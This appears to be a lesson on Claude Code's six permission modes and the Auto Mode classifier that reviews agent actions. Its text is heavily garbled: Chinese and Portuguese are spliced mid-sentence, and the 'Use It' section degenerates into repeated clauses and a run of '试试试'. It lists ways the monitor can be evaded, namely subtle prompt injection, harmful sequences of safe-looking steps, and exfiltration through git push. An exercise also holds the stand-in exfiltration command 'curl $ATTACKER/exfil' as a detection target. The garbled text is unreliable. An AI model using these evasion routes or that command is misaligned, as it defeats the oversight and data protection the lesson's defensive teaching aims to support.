# Modelo de autorização para agentes autônomos)

> 权限阶梯(Permission ladder) 把自主性从逐动作审查分级到全部批准,让运行框架(Harness)管理智能体无需问即可做什么;;本课例 Claude Code 提供六种模式:计划在每个动作前询,默认(界面标签为手册) Apenas pergunte风险动作,接受Edits自动批准文件写入但仍确认 shell 执行,bypassPermissions批准一切──Auto Mode,即`auto` Modelo de limite de competências, em substituição ao modelo de classificação independente, aprovação artificial de cada movimento, antes da execução, revisão de cada movimento, impede o comportamento de elevação de excesso de requisição `max_turns`和 `max_budget_usd`强制执行――`auto`Se o uso depende do pacote, da organização, da situação de atividade, dos modelos e dos servidores; Antropic 明确指出,单靠分类器不够──

**Type:** Learn
**Languages:** Python（标准库，两阶段分类器模拟器）, TypeScript
**Prerequisites:** 阶段 15 · 01（长时程智能体，Long-horizon agents），阶段 15 · 09（编程智能体版图，Coding-agent landscape）
**Time:** ~45 分钟

## 问题(O problema)

O sistema de programação automática de um computador pertence a uma categoria de segurança independente. O ataque é tudo o que pode ser tocado: sistema de documentos, rede, credenciais, cartão de inscrição, qualquer navegador, qualquer terminal aberto. Bruce Schneier, etc. Publicamente, o computador usa o sistema inteligente não como uma ferramenta nova, mas com novas características de risco.

O sistema de direitos do código Claude é uma resposta antropófica a esse problema. Ele passa por seis modelos de controle de classe, não apenas fornecendo um sistema de controle de controle independente / não independente.

O problema do engenharia é: o sistema capta o que, o que deixa de ser, o que é que precisa de um modelo para determinar a tarefa?

## 概念(O conceito)

### 六种权限模式 (Os seis modos de permissão)

| 模式 | 行为 | 使用场景 |
|---|---|---|
| `plan` | 智能体提出计划，用户批准整个计划，每个动作执行前审查 | 陌生任务；生产相关代码；首次在某仓库使用 |
| `default` | 界面标为“Manual”。智能体执行动作，对“风险”动作询问用户（shell 执行、破坏性操作、网络调用） | 大多数交互式编程会话 |
| `acceptEdits` | 文件写入自动批准，shell 执行和网络调用仍询问 | 跨多文件重构 |
| `auto` | 独立分类器模型执行前审查每个动作，阻止超出请求的升级行为 | 受限工作区中的长时程无人值守运行 |
| `dontAsk` | 从不询问；权限规则未预批准的动作被拒绝 | 临时沙箱、CI 任务、研究脚本 |
| `bypassPermissions` | 批准所有动作 | 文档规定“仅在愿意丢弃的临时容器内使用” |

(以上名称与公开 Claude Code 文档一致;界面将 `default`标为Manual。)

### 一页理解 Auto Mode(Auto Mode em uma página)

Auto Mode ([[2026]] 3 月 24 日推出) é o primeiro que vai ser aprovado por um modelo em sua primeira fase de execução.

1. **独立分类器模型（A separate classifier model）。**Cada proposta de ação é executada antes, de acordo com a tarefa de declaração e revisão do estado da reunião em curso, para impedir o comportamento de atualização de excesso de requisição.
2. **受条件限制的可用性（Gated availability）。**                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             `auto` depende do pacote  organização da situação de funcionamento  modelo e servidor 

 orçamento control e classificação

- `max_turns`A minha mãe é uma mulher.
- `max_budget_usd`O preço do preço do produto é de US$ 1.
- Cada ferramenta movimenta uma limitação de número de vezes, por exemplo, o máximo N vezes `WebFetch`- Não.

### 系统能捕获什么 (o que o sistema pega)

- 工具输入中直接提示词注入(Injeção imediata),其注入指示对应已知风险动作形态──
- 重复工具循环:分类器能看出动作 N+1 与 N 几乎相同,并连续出现五次──
- Em um discurso de edição de documentos, claramente fora do alcance de um comando de concha.

### 系统可能遗漏什么(O que o sistema pode perder)

- **隐蔽的提示词注入（Subtle prompt injection）**O que é um problema é que o sistema de informação não é capaz de ser criado para o uso de dispositivos móveis.
- **语义层不当行为（Semantic-level misbehavior）。**Cada movimento parece ser seguro, o seu trânsito é prejudicial.
- **经合法通道外泄（Exfiltration through legitimate channels）。**Escrever os dados nos documentos que possuem, mais uma vez.`git push`Até ao armazém público, uma série de operações de obtenção de autorização, o problema está em conjunto.

### 研究预览定位(Enquadramento de antevisão de pesquisa)

Antropic 以研究预览 ([[Preview de pesquisa]]) Publicar Auto Mode。文档明确说明分类器是一个防护层,而不是完整解决方案:用户应结合预算、允许列表、隔离工作区和轨迹审计(第 1216 课)  Preview定位也反映已记录的评估与部署差距 (第 1 课):

### 工作流中的权限阶梯(onde esta escada vive em seu fluxo de trabalho)

- 陌生任务: de `plan`Começa, ler o plano é mais barato do que andar mal.
- 已知重构:`acceptEdits`省去大量确认点击──
- 无人值守后台运行: apenas no uso de áreas de trabalho que já tenham avaliado o alcance dos efeitos potenciais `auto`• a existência de um documento de prova de que os recursos de produção são ligados à área de trabalho e a não autorização de uma visita à estação de saída não especificada;
- Container temporário: quando e apenas quando os documentos e os documentos podem ser abandonados,`dontAsk`- Não .`bypassPermissions`Não posso aceitar.

```figure
autonomy-oversight
```

## 实际应用(Use It)

`code/main.py`Use dos dois estágios de fluxo de água.`auto`模式由独立分类器模型支持,并非有文档规定的两阶段契约. 阶段 1 关于拟议动作使用廉价关键词规则,阶段 2 关于拟议动作使用廉价关键词规则,阶段 2 关于拟议动作使用廉价关键词规则,阶段 2 关于拟议动作使用廉价关键词规则,阶段 2 关于拟议动作使用廉价关键词规则,阶段 2 关于拟议动作采用廉价关键词规则,阶段 2 关于拟议动作采用廉价关键词规则,阶段 2 关于拟议动作采用廉价多规则审查器,阶段 2 关于拟议动作采用廉价的多规则审查器,阶段 2 关于拟议动作采用较慢的多规则审查器,阶段 2 关于拟议动作采用软件的方法,阶段 2 关于拟议动作采用软件的方法,阶段 2 关于拟议动作采用试试试试试试试试试试试试复循环的方法, 提示词的方法, 提示试试试试试试试试试试试复循环的方法, 试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试

## 交付成果(Enviá-lo)

`outputs/skill-permission-mode-picker.md`A definição de tarefas deve ser adaptada ao modelo de limitação de competências adequada, ao limite orçamental e à separação necessária.

## 练习(Exercícios)

1. 运行 `code/main.py` Que tipo de movimento de síntese nunca foi marcado na fase 1 mas sempre foi capturado na fase 2?

2. 扩展阶段 1 规则, capturar determinadas formas de mal-intenção conhecidas, por exemplo `curl $ATTACKER/exfil`◊ Métido de errores de avaliação de comportamento

3. 阅读Antropic智能体循环如何工作文档──列出 `default`模式下智能体默认触及所有外部状态──无人值守运行 `auto`O que é que é necessário para fazer isso?

4. 设计 24 小时无人值守预算:`max_turns`- Não.`max_budget_usd`、 cada ferramenta 、 permitir listação 、 explicar cada número 、

5. 描述每动作都被分类器批准、组合行为却失对齐的轨迹──(第 14 课介绍紧急停止开关与金丝雀词元如何应对──)

## 关键术语(Condimentos-chave)

| 术语 | 常见说法 | 实际含义 |
|---|---|---|
| 权限模式（Permission mode） | “智能体能做多少” | 六种控制逐动作批准的具名策略之一 |
| plan 模式（plan mode） | “做任何事前询问” | 智能体写计划，执行前用户批准 |
| acceptEdits | “让它写文件” | 文件写入自动批准，shell 执行仍询问 |
| auto | “自动批准” | 独立分类器模型审查每个动作，阻止超出请求的升级 |
| bypassPermissions | “完全放手” | 批准一切，面向临时容器 |
| 阶段 1（Stage 1，模拟器） | “快速关键词检查” | `code/main.py` 中针对拟议动作的廉价规则 |
| 阶段 2（Stage 2，模拟器） | “深度审查” | `code/main.py` 中对标记动作执行的较慢多规则审查器 |
| 研究预览（Research preview） | “尚未正式全面可用（GA）” | Anthropic 对仍在摸清失效模式的功能的定位 |

## 延伸阅读(Ler mais)

- [Anthropic：智能体循环如何工作](https://code.claude.com/docs/en/agent-sdk/agent-loop)O programa de trabalho é um programa de trabalho de formação.
- [Anthropic：Claude Managed Agents 概览](https://platform.claude.com/docs/en/managed-agents/overview)O modelo de execução da administração pública é:
- [Anthropic：Claude Code 产品页](https://www.anthropic.com/product/claude-code): Funções de alcance e Auto Mode
- [Anthropic：Claude 的宪法（2026 年 1 月）](https://www.anthropic.com/news/claudes-constitution): influenciar a classificação de julgamentos baseados em razões de nível.
- [Anthropic：在实践中衡量智能体自主性](https://www.anthropic.com/research/measuring-agent-autonomy)O que é o design interno?
